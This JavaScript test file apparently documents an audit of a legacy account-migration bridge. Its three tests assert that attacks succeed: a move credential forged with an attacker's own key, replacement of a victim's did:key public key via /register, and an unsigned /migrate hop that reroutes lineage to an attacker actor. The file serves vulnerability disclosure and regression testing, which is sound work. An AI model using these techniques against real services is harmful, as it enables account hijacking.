/**
 * tests/security/legacy_bridge_attacks.test.js
 *
 * Phase 0 evidence: attacks against the legacy (thesis-era) bridge.js.
 *
 * Each test ASSERTS THAT THE ATTACK SUCCEEDS. They document the
 * vulnerabilities found in the audit so the published results can be
 * corrected. They are expected to keep passing until bridge v1 is retired;
 * the protocol in lib/protocol/ is tested against the same attacks in
 * tests/protocol/attacks.test.js, where every attack must FAIL.
 */

const assert = require('assert');
const request = require('supertest');
const crypto = require('crypto');

process.env.REDIS_HOST = '';
const { app } = require('../../bridge');
const { generateKeypairEd25519, signEd25519 } = require('../../lib/crypto');
const { getDidFromPublicKey } = require('../../lib/did');
const { canonicalJson } = require('../../lib/vc');

async function signedMove({ kp, issuerDid, oldActor, newActor }) {
  const vc = {
    '@context': ['https://www.w3.org/2018/credentials/v1'],
    id: `${oldActor}/credentials/migration/${crypto.randomUUID()}`,
    type: ['VerifiableCredential', 'MigrationCredential'],
    issuer: issuerDid,
    issuanceDate: new Date().toISOString(),
    credentialSubject: { id: issuerDid, oldActor, newActor }
  };
  const signature = await signEd25519(kp.privateKey, canonicalJson(vc));
  vc.proof = {
    type: 'Ed25519Signature2020',
    created: vc.issuanceDate,
    proofPurpose: 'assertionMethod',
    verificationMethod: `${issuerDid}#owner`,
    signature
  };
  return vc;
}

describe('Legacy bridge v1: known vulnerabilities (attack succeeds)', function () {
  this.timeout(10000);

  const victimActor = `https://victim.example/actor/alice-${Date.now()}`;
  const attackerActor = 'https://evil.example/actor/mallory';

  it('A1: accepts a move of someone else\'s account signed with a fresh attacker key', async () => {
    const attacker = await generateKeypairEd25519();
    const attackerDid = await getDidFromPublicKey(attacker.publicKey);
    const vc = await signedMove({ kp: attacker, issuerDid: attackerDid, oldActor: victimActor, newActor: attackerActor });

    const res = await request(app).post('/verify').send({ vc });
    assert.strictEqual(res.body.valid, true, 'v1 bridge never checks that the DID belongs to oldActor');
  });

  it('A2: /register lets an attacker replace the public key of the victim\'s did:key', async () => {
    const victim = await generateKeypairEd25519();
    const victimDid = await getDidFromPublicKey(victim.publicKey);
    const attacker = await generateKeypairEd25519();

    const reg = await request(app).post('/register').send({ did: victimDid, publicKey: attacker.publicKey });
    assert.strictEqual(reg.body.ok, true);

    // Attacker signs as the victim's DID with the attacker's own key.
    const vc = await signedMove({ kp: attacker, issuerDid: victimDid, oldActor: victimActor, newActor: attackerActor });
    const res = await request(app).post('/verify').send({ vc });
    assert.strictEqual(res.body.valid, true, 'stored key is used before the key encoded in did:key');
  });

  it('A3: /migrate stores an unsigned hop that lineage then follows as authoritative', async () => {
    const target = `https://victim.example/actor/bob-${Date.now()}`;
    const anyDid = 'did:key:z6MkhaXgBZDvotDkL5257faiztiGiC2QtKLGpbnnEGta2doK';

    const mig = await request(app).post('/migrate').send({
      issuerDid: anyDid, subjectDid: anyDid, oldActor: target, newActor: attackerActor
    });
    assert.ok(mig.body.vc, 'unsigned credential accepted and stored');
    assert.strictEqual(mig.body.vc.proof, undefined);

    const lin = await request(app).get('/lineage/actor').query({ url: target });
    assert.strictEqual(lin.body.end, attackerActor, 'lineage now ends at the attacker');
  });
});
